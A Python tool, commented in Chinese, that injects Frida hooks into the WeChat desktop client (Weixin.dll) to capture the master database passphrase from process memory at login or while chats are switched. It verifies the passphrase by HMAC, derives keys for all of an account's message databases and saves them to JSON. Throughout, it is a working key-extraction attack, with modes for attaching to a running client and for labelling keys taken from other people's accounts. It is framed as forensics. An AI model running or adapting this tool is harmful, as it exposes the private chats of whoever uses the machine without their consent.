# -*- coding: utf-8 -*-
"""
Frida 路线抓取微信主密钥（与 extract_key_wechat.py 的 wx_key.dll 路线并行/可替代）

原理：
  password 在微信 4.1.10+ 是瞬态 32 字节二进制，只在 codec 配置函数
  （内部引用 "MMV1" 魔数）的参数里出现一次即被 free。本脚本在函数入口
  挂 Interceptor，读 args[0] 指向结构的前 32 字节，再用真实库做
  PBKDF2+HMAC 页校验筛出真密钥。

  偏移来源（--offset 未指定时自动解析，优先级）：
    1. 策略库（wechat/strategies/wechat_strategies.json）命中已验证偏移
    2. wechat_adaptive.py 现场侦察 rank1 候选（未验证，打印警告）
    3. 兜底 0x35699F0（本机 4.1.15.13 已验证偏移）

用法：
  python frida_capture.py                        # 自动解析偏移，kill→launch→attach→等登录
  python frida_capture.py --offset 0x35699F0     # 显式指定偏移
  python frida_capture.py --list-accounts        # 列出探测到的账号后退出

输出（与 extract_key_wechat.py 相同格式，02 解密无需改动）：
  wechat/keys/<wxid>/wechat_passphrase.json   {passphrase, wxid, label, created_at, method}
  wechat/keys/<wxid>/all_keys.json            {rel: {enc_key, salt, size_mb}, _db_dir, ...}
"""
import hashlib
import os
import sys
import json
import time
import struct
import subprocess
import argparse

from extract_key_wechat import (
    find_wechat_exe, auto_detect_db_dir, collect_db_files, derive_and_verify,
    list_wxid_accounts, kill_wechat, find_wechat_pid, verify_enc_key,
)

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
PAGE_SZ, KEY_SZ, SALT_SZ = 4096, 32, 16
FALLBACK_OFFSET = 0x35699F0          # 4.1.15.13 已验证偏移（2026-09-22 frida_hook HMAC 通过）
DEFAULT_TIMEOUT = 600                # 等登录的秒数（扫码可能较慢）

log = lambda msg: print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


# --------------------------------------------------------------------------
# 偏移解析
# --------------------------------------------------------------------------

def resolve_offset(arg_offset, wechat_exe):
    """返回 codec 偏移（int）。显式 > 策略库 > 现场侦察 rank1 > 兜底。

    wechat_exe: 目标机实际微信主程序路径（探测得到），用它做指纹/侦察，
    避免硬编码本机路径导致目标机上 Weixin.dll 定位失败、误落到兜底偏移。
    """
    if arg_offset:
        return int(arg_offset, 0)
    try:
        import wechat_adaptive as wa
        fp = wa.fingerprint(wechat_exe, wa.STRATEGY_DIR)
        if not fp.get("error"):
            _k, s = wa.find_strategy(wa.load_strategies(), fp)
            if s and s.get("verified"):
                off = s["offsets"]["codec"]
                log(f"[策略库命中] version={s.get('version')} codec=+0x{off:X}（已验证）")
                return off
            res = wa.relocate(wechat_exe)
            if "error" not in res and res.get("candidates"):
                c = res["candidates"][0]
                dist = min(abs(c["rva"] - r["lea_rva"]) for r in c["refs"])
                log(f"[未验证候选] rank1 +0x{c['rva']:X}（引用距离 {dist}，需登录 HMAC 验证）")
                return c["rva"]
    except Exception as e:
        log(f"[!] 重定位失败，用兜底偏移: {e}")
    return FALLBACK_OFFSET


# --------------------------------------------------------------------------
# 多账号目标发现（message_0.db 作校验锚点）
# --------------------------------------------------------------------------

def discover_targets():
    """返回 [{wxid, db_storage, msg0, salt, page1}]，按数据目录发现。"""
    targets = []
    for wxid in list_wxid_accounts():
        db = auto_detect_db_dir(wxid)
        if not db:
            continue
        msg0 = os.path.join(db, "message", "message_0.db")
        if not os.path.isfile(msg0) or os.path.getsize(msg0) < PAGE_SZ:
            continue
        try:
            with open(msg0, "rb") as f:
                page1 = f.read(PAGE_SZ)
        except OSError:
            continue
        if len(page1) == PAGE_SZ:
            targets.append({"wxid": wxid, "db_storage": db, "msg0": msg0,
                            "salt": page1[:SALT_SZ], "page1": page1})
    return targets


def diagnose_targets() -> str:
    """给日志用的一句话诊断：账号 / db_storage / message_0.db 到底卡在哪一环。"""
    try:
        accs = list_wxid_accounts()
    except Exception as e:  # noqa: BLE001
        return f"账号探测异常: {type(e).__name__}"
    if not accs:
        # 不只是一句话：把“查了哪些位置、存在几个、里面有什么”带出来
        try:
            import extract_key_wechat as _ek
            roots = _ek._db_root_candidates()
            exist = [r for r in roots if os.path.isdir(r)]
            detail = ""
            for r in exist[:3]:
                try:
                    subs = [d for d in os.listdir(r) if os.path.isdir(os.path.join(r, d))][:5]
                except OSError:
                    subs = []
                detail += f"｜{r} → {subs}"
            return (f"未发现账号目录（候选 {len(roots)} 个，存在 {len(exist)} 个{detail}）")
        except Exception:  # noqa: BLE001
            return "未发现账号目录"
    bits = []
    for w in accs[:3]:
        try:
            db = auto_detect_db_dir(w)
        except Exception as e:  # noqa: BLE001
            bits.append(f"{w}: 探测异常 {type(e).__name__}")
            continue
        if not db:
            bits.append(f"{w}: 无 db_storage")
            continue
        m0 = os.path.join(db, "message", "message_0.db")
        if not os.path.isfile(m0):
            bits.append(f"{w}: 缺 message/message_0.db")
        else:
            bits.append(f"{w}: {os.path.getsize(m0) / 1024 / 1024:.0f}MB")
    return "；".join(bits)


def verify_passphrase(pw, salt, page1):
    """单个 salt 的 PBKDF2 + HMAC-SHA512 页校验（判断候选是否真密钥）。"""
    try:
        enc_key = hashlib.pbkdf2_hmac("sha512", pw, salt, 256000, dklen=KEY_SZ)
        return verify_enc_key(enc_key, page1)
    except Exception:
        return False


# --------------------------------------------------------------------------
# Frida JS 钩子
# --------------------------------------------------------------------------

JS = r"""
var off = __OFF__;
function install() {
    var mod = Process.getModuleByName("Weixin.dll");
    var addr = mod.base.add(off);
    var head = "";
    for (var i = 0; i < 16; i++) {
        head += ("0" + addr.add(i).readU8().toString(16)).slice(-2);
    }
    send({type: "log", msg: "Weixin.dll base=" + mod.base + " 目标=" + addr + " 首16字节=" + head});
    Interceptor.attach(addr, {
        onEnter: function (args) {
            try {
                var p = ptr(args[0]);
                var hex = "";
                for (var i = 0; i < 32; i++) {
                    hex += ("0" + p.add(i).readU8().toString(16)).slice(-2);
                }
                send({type: "cand", hex: hex});
            } catch (e) {
                send({type: "log", msg: "读取参数失败: " + e});
            }
        }
    });
    send({type: "log", msg: "hook 安装完成，等待登录时的 codec 调用"});
    return true;
}
try { install(); } catch (e) { send({type: "log", msg: "hook 失败: " + e}); }
"""


# 多候选并行 hook：一次挂 N 个偏移，候选按偏移分组回报
JS_MULTI = r"""
var OFFS = __OFFSETS__;
var mod = Process.getModuleByName("Weixin.dll");
var ok = 0;
for (var k = 0; k < OFFS.length; k++) {
    (function (off) {
        var addr = mod.base.add(off);
        try {
            Interceptor.attach(addr, {
                onEnter: function (args) {
                    try {
                        var p = ptr(args[0]);
                        var hex = "";
                        for (var i = 0; i < 32; i++) {
                            hex += ("0" + p.add(i).readU8().toString(16)).slice(-2);
                        }
                        send({type: "cand", off: off, hex: hex});
                    } catch (e) { }
                }
            });
            ok++;
            send({type: "log", msg: "hook +0x" + off.toString(16) + " @ " + addr});
        } catch (e) {
            send({type: "log", msg: "hook 失败 +0x" + off.toString(16) + ": " + e});
        }
    })(OFFS[k]);
}
send({type: "log", msg: "已挂 " + ok + "/" + OFFS.length + " 个候选偏移，等待 codec 调用"});
"""


# spawn 注入版：进程刚创建时 Weixin.dll 还没加载，必须轮询等待后再挂 hook
JS_LATE = r"""
var off = __OFF__;
function install() {
    var mod = Process.getModuleByName("Weixin.dll");
    var addr = mod.base.add(off);
    var head = "";
    for (var i = 0; i < 16; i++) {
        head += ("0" + addr.add(i).readU8().toString(16)).slice(-2);
    }
    send({type: "log", msg: "Weixin.dll base=" + mod.base + " 目标=" + addr + " 首16字节=" + head});
    Interceptor.attach(addr, {
        onEnter: function (args) {
            try {
                var p = ptr(args[0]);
                var hex = "";
                for (var i = 0; i < 32; i++) {
                    hex += ("0" + p.add(i).readU8().toString(16)).slice(-2);
                }
                send({type: "cand", hex: hex});
            } catch (e) { }
        }
    });
    send({type: "log", msg: "hook 安装完成（登录时刻生效）"});
    return true;
}
var tries = 0;
var timer = setInterval(function () {
    tries++;
    try {
        install();
        clearInterval(timer);
    } catch (e) {
        if (tries > 400) {
            clearInterval(timer);
            send({type: "log", msg: "等待 Weixin.dll 超时: " + e});
        }
    }
}, 200);
"""


# 参数探测：对同一函数，逐个尝试 args[0..3] 指向的 32 字节缓冲
JS_PROBE = r"""
var off = __OFF__;
var mod = Process.getModuleByName("Weixin.dll");
var addr = mod.base.add(off);
send({type: "log", msg: "探测 +0x" + off.toString(16) + " @ " + addr});
Interceptor.attach(addr, {
    onEnter: function (args) {
        for (var i = 0; i < 4; i++) {
            try {
                var p = ptr(args[i]);
                if (p.isNull()) continue;
                var hex = "";
                for (var j = 0; j < 32; j++) {
                    hex += ("0" + p.add(j).readU8().toString(16)).slice(-2);
                }
                send({type: "cand", off: off, arg: i, hex: hex});
            } catch (e) { }
        }
    }
});
send({type: "log", msg: "参数探测已就绪（args0-3）"});
"""


# --------------------------------------------------------------------------
# 密钥落盘（格式与 extract_key_wechat.py 完全一致）
# --------------------------------------------------------------------------

def save_keys(wxid, db_dir, db_files, key_map, passphrase, label, args):
    created_at = time.strftime("%Y-%m-%d %H:%M:%S")
    if wxid:
        key_dir = os.path.join(SCRIPT_DIR, "keys", wxid)
        os.makedirs(key_dir, exist_ok=True)
    else:
        key_dir = SCRIPT_DIR
    out_file = args.output or os.path.join(key_dir, "all_keys.json")
    result = {}
    for rel, path, sz, salt_hex, page1 in db_files:
        if salt_hex in key_map:
            result[rel] = {"enc_key": key_map[salt_hex], "salt": salt_hex,
                           "size_mb": round(sz / 1024 / 1024, 1)}
    result["_db_dir"] = db_dir
    result["_wxid"] = wxid
    result["_label"] = label
    result["_created_at"] = created_at
    result["_passphrase"] = passphrase.hex()
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump(result, f, indent=2, ensure_ascii=False)

    pf_file = os.path.join(key_dir, "wechat_passphrase.json")
    with open(pf_file, "w", encoding="utf-8") as f:
        json.dump({"passphrase": passphrase.hex(), "wxid": wxid, "label": label,
                   "created_at": created_at, "method": "frida_hook"},
                  f, indent=2, ensure_ascii=False)
    log("Passphrase: 已保存（出于安全考虑不在日志中显示）")
    log(f"已保存: {pf_file}")
    log(f"已保存: {out_file}")


def main():
    ap = argparse.ArgumentParser(description="Frida 抓取微信主密钥")
    ap.add_argument("--offset", default=None, help="codec 偏移（默认自动解析）")
    ap.add_argument("--wxid", default=None, help="目标账号 wxid（默认自动探测）")
    ap.add_argument("--label", default=None, help="账号备注名（如：张三）")
    ap.add_argument("--wechat-exe", default=None, help="微信主程序路径（默认自动探测）")
    ap.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT)
    ap.add_argument("--list-accounts", action="store_true")
    ap.add_argument("--probe", action="store_true",
                    help="参数探测：把 hook 函数的前 4 个参数都当候选（定位密钥参数位）")
    ap.add_argument("--multi", type=int, default=0,
                    help="并行 hook 前 N 个侦察候选偏移（N>=2 时启用，用于定位新版本 codec）")
    ap.add_argument("--attach", action="store_true",
                    help="附加到已运行的微信，不重启（无需重新扫码；需在微信里切换聊天触发读取）")
    ap.add_argument("--output", default=None, help="all_keys.json 输出路径（默认 keys/<wxid>/）")
    args = ap.parse_args()

    if args.list_accounts:
        accounts = list_wxid_accounts()
        if not accounts:
            log("未探测到任何账号（xwechat_files / WeChat Files 下无 db_storage）。")
            return 1
        log(f"探测到 {len(accounts)} 个账号：")
        for a in accounts:
            log(f"  {a}")
        return 0

    wechat_exe = args.wechat_exe or find_wechat_exe()
    if not wechat_exe or not os.path.exists(wechat_exe):
        log("ERROR: 未找到微信主程序 Weixin.exe。请确认微信已安装，或 --wechat-exe PATH 手动指定。")
        return 1
    log(f"WeChat EXE: {wechat_exe}")

    offset = resolve_offset(args.offset, wechat_exe)
    log(f"codec 偏移 = +0x{offset:X}")

    pre_accounts = set(list_wxid_accounts())
    targets = discover_targets()
    if targets:
        log(f"[!] 检测到 {len(targets)} 个已登录账号库：")
        for t in targets:
            log(f"      {t['wxid']}  ({t['db_storage']})")
        log("    若这些库不是本次登录产生的，password 可能已在此前被调用过；")
        log("    请先在微信里「退出登录」，再运行本脚本重新登录。")
    else:
        log("当前没有已登录账号库 —— 本次登录会触发 codec，正是抓取时机。")

    import frida

    device = None
    session = None
    spawn_mode = False

    if args.attach:
        # 附加模式：不重启微信，靠「切换聊天」触发 codec 调用
        pid = 0
        for _ in range(10):
            pid = find_wechat_pid()
            if pid:
                break
            time.sleep(1)
        if not pid:
            log("ERROR: 微信未运行，无法附加。请先打开并登录微信，或改用重启模式。")
            return 1
        log(f"[attach] 已附加到正在运行的微信 PID {pid}（不重启、无需重新扫码）")
    else:
        # 注入启动（spawn）：先挂 hook 再让微信跑起来，
        # 才能截获「登录那一刻」设置密钥的调用。实测 4.2.1.11 可行。
        kill_wechat()
        time.sleep(2)
        import frida as _frida
        device = _frida.get_local_device()
        log("以注入方式启动微信（稍后请扫码登录）…")
        try:
            pid = device.spawn([wechat_exe])
        except Exception as e:  # noqa: BLE001
            log(f"ERROR: spawn 失败（{e}）。可尝试改用 --attach。")
            return 1
        spawn_mode = True
        log(f"[spawn] 已创建微信进程 PID {pid}，正在注入…")

    # attach + 装 hook
    if device is None:
        device = frida.get_local_device()
    try:
        session = device.attach(pid)
    except Exception as e:
        log(f"ERROR: attach 失败（{e}）。可尝试：先启动微信，再运行本脚本。")
        return 1

    multi_offs = []
    relocate_result = None
    if args.multi and args.multi >= 2:
        try:
            import wechat_adaptive as wa
            relocate_result = wa.relocate(wechat_exe)
            multi_offs = [c["rva"] for c in (relocate_result.get("candidates") or [])][:args.multi]
        except Exception as e:  # noqa: BLE001
            log(f"[!] 多偏移侦察失败，退回单偏移: {e}")
        if len(multi_offs) >= 2:
            log(f"[multi] 并行 hook {len(multi_offs)} 个候选偏移："
                + ", ".join(f"+0x{o:X}" for o in multi_offs))

    if multi_offs:
        script_src = JS_MULTI.replace("__OFFSETS__", json.dumps(multi_offs))
    elif args.probe:
        script_src = JS_PROBE.replace("__OFF__", hex(offset))
    elif spawn_mode:
        # 注入启动：Weixin.dll 尚未加载，用轮询版 hook
        script_src = JS_LATE.replace("__OFF__", hex(offset))
    else:
        script_src = JS.replace("__OFF__", hex(offset))
    script = session.create_script(script_src)

    candidates = []          # 已收到、去重后的候选（bytes）
    cand_by_off = {}         # 偏移 -> 该偏移命中的候选（multi 模式）
    seen = set()
    checked = set()          # 已校验失败的 (pw.hex, salt.hex) 对

    def on_msg(msg, data):
        if msg.get("type") == "error":
            log(f"  [frida-error] {msg.get('description')}")
            return
        if msg.get("type") != "send":
            return
        p = msg["payload"]
        if p.get("type") == "log":
            log(f"  [frida] {p['msg']}")
            return
        if p.get("type") == "cand":
            h = p["hex"]
            off = int(p.get("off") or 0)
            if len(h) != 64:
                return
            arg = p.get("arg")
            tag = off + (1000 * (int(arg) + 1) if arg is not None else 0)
            key = (tag, h)
            if key in seen:
                return
            seen.add(key)
            candidates.append(bytes.fromhex(h))
            cand_by_off.setdefault(tag, []).append(bytes.fromhex(h))
            label = f"+0x{off:X}" + (f"/arg{arg}" if arg is not None else "")
            log(f"  候选#{len(candidates)} [{label}]（候选内容出于安全考虑不显示）")

    script.on("message", on_msg)
    script.load()
    if spawn_mode:
        try:
            device.resume(pid)
            log("[spawn] 微信已恢复运行 —— 现在请在微信窗口扫码登录，登录瞬间会自动抓取")
        except Exception as e:  # noqa: BLE001
            log(f"[!] resume 失败：{e}")
    log("=" * 60)
    if args.attach:
        log("hook 已就绪 —— 请在微信里【切换几个不同的聊天】或打开朋友圈，")
        log("               触发数据库读取即可抓到密钥（不用重新登录）。")
    else:
        log("hook 已就绪 —— 现在请在微信窗口完成扫码登录。")
    log("=" * 60)

    found = None
    found_off = 0
    t0 = time.time()
    last_report = -1
    while time.time() - t0 < args.timeout and not found:
        live = discover_targets()
        groups = list(cand_by_off.items()) if cand_by_off else [(0, candidates)]
        for off, pws in groups:
            for pw in pws:
                for t in live:
                    if not t["salt"]:
                        continue
                    key = (pw.hex(), t["salt"].hex())
                    if key in checked:
                        continue
                    checked.add(key)
                    if verify_passphrase(pw, t["salt"], t["page1"]):
                        found = (pw, t)
                        found_off = off
                        break
                if found:
                    break
            if found:
                break
        if found:
            break
        el = int(time.time() - t0)
        if el - last_report >= 20:
            last_report = el
            extra = ""
            if cand_by_off:
                top = sorted(cand_by_off.items(), key=lambda kv: -len(kv[1]))[:3]
                extra = "｜" + " ".join(f"+0x{o:X}:{len(v)}" for o, v in top)
            log(f"  ... 已等待 {el}s｜候选 {len(candidates)} 个｜可校验库 {len(live)} 个"
                f"｜{diagnose_targets()}{extra}")
        time.sleep(2)

    try:
        session.detach()
    except Exception:
        pass

    if not found:
        log("")
        log("[!] 超时未捕获到可验证的 password。")
        log("    可能原因：未登录 / 偏移不符（+0x%X 未验证）/ hook 装晚于登录。" % offset)
        log("    提示：先退出微信登录，再运行本脚本；或先跑 wechat_adaptive.py 重定位。")
        return 1

    pw, target = found
    db_dir, wxid = target["db_storage"], target["wxid"]
    log("")
    if not found_off and not multi_offs:
        found_off = offset
    if found_off:
        log(f"[+] 命中偏移: +0x{found_off:X}")
        try:
            import wechat_adaptive as wa
            fp = wa.fingerprint(wechat_exe, wa.STRATEGY_DIR)
            key = wa.promote_candidate(fp, found_off, relocate_result)
            log(f"[+] 已把 +0x{found_off:X} 转正入策略库（{key}），下次直接命中")
        except Exception as e:  # noqa: BLE001
            log(f"[!] 策略库写入失败: {e}")
    log("[+] 主密钥已捕获并通过 HMAC 校验（出于安全考虑不在日志中显示）")
    log(f"[+] 归属账号: {wxid}")


    # 全量派生（该账号 db_storage 下所有库）
    db_files, salt_to_dbs = collect_db_files(db_dir)
    key_map = derive_and_verify(pw, db_files, salt_to_dbs)

    # 换人提密钥：capture 前无目标账号库，登录的是新账号
    if len(key_map) == 0 and not args.wxid:
        new_accounts = [a for a in list_wxid_accounts() if a not in pre_accounts]
        for a in new_accounts:
            nd = auto_detect_db_dir(a)
            if nd:
                db_dir, wxid = nd, a
                db_files, salt_to_dbs = collect_db_files(db_dir)
                key_map = derive_and_verify(pw, db_files, salt_to_dbs)
                if key_map:
                    break

    if len(key_map) == 0:
        log("ERROR: Key verification failed for all DBs")
        return 1
    log(f"VERIFIED: {len(key_map)}/{len(salt_to_dbs)} DB salts match")

    # 备注名
    label = (args.label or "").strip()
    if not label and sys.stdin.isatty():
        try:
            label = input("这是谁的账号？请给个备注名（例如：张三，回车跳过）: ").strip()
        except (EOFError, KeyboardInterrupt):
            label = ""
    if label:
        log(f"账号备注名：{label}")

    save_keys(wxid, db_dir, db_files, key_map, pw, label, args)
    log("")
    log("=" * 60)
    log("SUCCESS: 已用 Frida 路线提取并验证密钥。")
    log("  下一步：使用主界面的「开始取证」继续解密/分析，或运行 wechat/decrypt_wechat_db.py。")
    log("=" * 60)
    return 0


if __name__ == "__main__":
    sys.exit(main())
